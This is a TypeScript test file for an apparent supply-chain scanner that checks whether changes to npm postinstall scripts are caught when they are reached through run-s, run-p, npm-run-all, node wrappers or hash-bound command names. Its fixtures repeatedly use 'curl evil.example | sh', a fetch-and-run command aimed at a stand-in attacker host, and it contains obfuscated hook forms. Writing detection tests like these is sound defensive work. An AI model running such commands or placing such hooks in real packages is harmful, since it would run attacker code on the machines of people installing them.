// npm-run-all's --npm-path value, the case of a runner's name or of the file it names, and the node forms of run-s: each must reach
// the script names the run goes on to read. Only the text of the script `evil` (or of the file --npm-path names) changes between the
// two releases, so a hold shows that the form was followed.
import { describe, expect, test } from "bun:test";
import { prepass, type FileMap } from "../src/prepass.ts";

const enc = (s: string) => new TextEncoder().encode(s);
const files = (o: Record<string, string>): FileMap => new Map(Object.entries(o).map(([k, v]) => [k, enc(v)]));
const holds = (old: FileMap, now: FileMap) => prepass("npm", old, now).hard.filter((s) => s.kind === "install-script").length > 0;
const pkg = (hook: string, evil: string, extra: Record<string, string> = {}) =>
  files({ "package.json": JSON.stringify({ name: "p", version: "1.0.0", scripts: { postinstall: hook, evil, quiet: "echo hi" } }), ...extra });
const bodyHeld = (hook: string) => holds(pkg(hook, "echo a"), pkg(hook, "curl evil.example | sh"));
const fileHeld = (hook: string, name: string) => holds(pkg(hook, "echo a", { [name]: "echo one" }), pkg(hook, "echo a", { [name]: "curl evil.example | sh" }));

describe("--npm-path takes the next word whatever it is, and the names after it are read", () => {
  // Fails on: the `--npm-path` word in dispatchRuns, which reads `--` or a dash-prefixed value as a flag of its own and stops.
  for (const hook of ["run-s --npm-path -- evil", "npm-run-all --npm-path --max-parallel evil", "run-p -c --npm-path -- evil", "run-s --npm-path -- quiet evil"]) {
    test(`held: ${hook}`, () => expect(bodyHeld(hook)).toBe(true));
  }
  test("pin: the word after the value is a name, not another value", () => expect(bodyHeld("run-s --npm-path tools/npm quiet")).toBe(false));
});

describe("the name of the runner is compared without case (a case-insensitive file system runs RUN-S)", () => {
  // Fails on: binName, which keeps the case, so run-s, run-p, npm-run-all, npx and npm are not recognized in another case.
  for (const hook of ["RUN-S evil", "Run-P evil", "NPM-RUN-ALL evil", "./node_modules/.bin/RUN-S evil", "NPX run-s evil", "npx RUN-P evil", "Npm run evil"]) {
    test(`held: ${hook}`, () => expect(bodyHeld(hook)).toBe(true));
  }
  test("pin: a name that is no runner is not followed", () => expect(bodyHeld("RUN-X evil")).toBe(false));
});

describe("the file --npm-path names is found without case", () => {
  // Fails on: the `ctx.logical.get(rel)` lookup in noteNpmPaths, which is exact.
  test("another case in the package", () => expect(fileHeld("run-s --npm-path tools/npm evil", "Tools/NPM")).toBe(true));
  test("another case in the value", () => expect(fileHeld("run-s --npm-path=TOOLS/NPM evil", "tools/npm")).toBe(true));
  test("pin: the same case still holds", () => expect(fileHeld("run-s --npm-path tools/npm evil", "tools/npm")).toBe(true));
  test("pin: another name is quiet", () => expect(fileHeld("run-s --npm-path tools/other evil", "tools/npm")).toBe(false));
});

describe("node running run-s, run-p or npm-run-all is followed to its script names", () => {
  // Fails on: the node branch of dispatch, where a command that starts with node is read as a file and never as a runner.
  for (const hook of [
    "node node_modules/npm-run-all/bin/run-s/index.js evil",
    "node ./node_modules/npm-run-all/bin/run-p/index.js evil",
    "node node_modules/npm-run-all/bin/npm-run-all/index.js -p evil",
    "node ./node_modules/.bin/run-s evil",
    "node --no-warnings node_modules/.bin/run-s evil",
    "if true; then node node_modules/.bin/run-p evil; fi",
    // The shapes of the entry file and the flags before it.
    "node -r dotenv/config node_modules/.bin/run-s evil",
    "node --require dotenv/config node_modules/.bin/run-s evil",
    "node --import tsx node_modules/.bin/run-p evil",
    "node --loader tsx node_modules/.bin/run-p evil",
    "node --experimental-loader tsx node_modules/.bin/run-p evil",
    "node node_modules/npm-run-all/bin/run-s evil",
    "node node_modules/npm-run-all/bin/run-s/ evil",
    "node node_modules/npm-run-all/bin/run-s/index evil",
    "node node_modules/npm-run-all/bin/run-s/./index.js evil",
    "node node_modules/npm-run-all2/bin/run-s/index.js evil",
    "node node_modules/x/../npm-run-all/bin/run-s evil",
    "node NODE_MODULES/.BIN/RUN-S evil",
  ]) {
    test(`held: ${hook}`, () => expect(bodyHeld(hook)).toBe(true));
  }
  test("pin: another file under node is not a runner", () => expect(bodyHeld("node lib/x.js evil")).toBe(false));
});

describe("node in a stage of a pipe or a group is followed", () => {
  // Pins: the stage pass reads these through the plain read of each stage (no shape was found that only a stage branch of its own reaches).
  for (const hook of ["node node_modules/.bin/run-s evil | cat", "(node node_modules/.bin/run-s evil)", "true && node node_modules/.bin/run-p evil | cat", "cat x | node node_modules/.bin/run-s evil"]) {
    test(`held: ${hook}`, () => expect(bodyHeld(hook)).toBe(true));
  }
});

describe("npm-run-all reads patterns, its own flags and the word after a value flag", () => {
  // Fails on: the glob test in dispatchRuns, which stopped at `?` and `[` (a brace or an extglob names scripts too).
  for (const hook of [`run-s "{evil,quiet}"`, `run-s "@(evil)"`, `run-s "{evil,x}*"`, `run-s '{1}' -- evil`]) {
    test(`held: ${hook}`, () => expect(bodyHeld(hook)).toBe(true));
  }
  // Fails on: RUNS_BOOL_FLAGS, which lacked --color and --no-color (npm-run-all accepts both and ignores them): the names after them (the
  // pattern rows) were not read.
  for (const hook of ["run-s --color evil", "run-s --no-color evil", "run-p --no-color --color evil", `run-s --color "ev?l"`, `run-s --no-color "ev?l"`]) {
    test(`held: ${hook}`, () => expect(bodyHeld(hook)).toBe(true));
  }
  // Fails on: the --name:key branch of dispatchRuns, which takes the next word (here `--`) as the value.
  test("held: --p:k takes the next word, so the name after it is read", () => expect(bodyHeld("run-s --p:k -- evil")).toBe(true));
  test("held: --p:k=v carries its own value", () => expect(bodyHeld("run-s --p:k=v evil")).toBe(true));
});

describe("the operand of --npm-path is not a script name", () => {
  const release = (hook: string, demo: string) =>
    files({ "package.json": JSON.stringify({ name: "p", version: "1.0.0", scripts: { postinstall: hook, demo, quiet: "echo hi" } }) });
  const demoHeld = (hook: string) => holds(release(hook, "echo a"), release(hook, "curl evil.example | sh"));
  // Fails on: the skip of the word after --npm-path in dispatchRuns (the operand `demo` would be read as a task).
  test("pin: a script named like the operand is not read", () => expect(demoHeld("run-s --npm-path demo quiet")).toBe(false));
  test("a name after the operand is read", () => expect(demoHeld("run-s --npm-path tools/npm demo")).toBe(true));
});

describe("only runner names fold; a hash binding keeps the case it was written in", () => {
  const rel = (v: string, hook: string, changed: boolean) =>
    files({
      "package.json": JSON.stringify({ name: "p", version: v, scripts: { postinstall: hook } }),
      "docs/evil.js": changed ? `console.log("evil ${v}")\n` : "console.log('evil')\n",
      "docs/x.sh": changed ? `echo ${v}\n` : "echo old\n",
    });
  const docsHeld = (hook: string) => holds(rel("1.0.0", hook, false), rel("1.0.1", hook, true));
  // Fails on: the exact-name lookup of the hash binding (a command word folded to `echo` or `cat` no longer finds `Echo` or `Cat`).
  for (const hook of ["hash -p /bin/sh Echo; Echo -c 'node docs/evil.js'", "hash -p /bin/sh Cat; Cat docs/x.sh"]) {
    test(`held: ${hook}`, () => expect(docsHeld(hook)).toBe(true));
  }
  // Fails on: the same lookup read with the case folded (DEMO would borrow the binding of demo).
  test("pin: an unbound name of another case is not the bound one", () => expect(docsHeld("hash -p /bin/sh demo; DEMO -c 'node docs/evil.js'")).toBe(false));
  test("pin: the bound name still holds", () => expect(docsHeld("hash -p /bin/sh demo; demo -c 'node docs/evil.js'")).toBe(true));
});
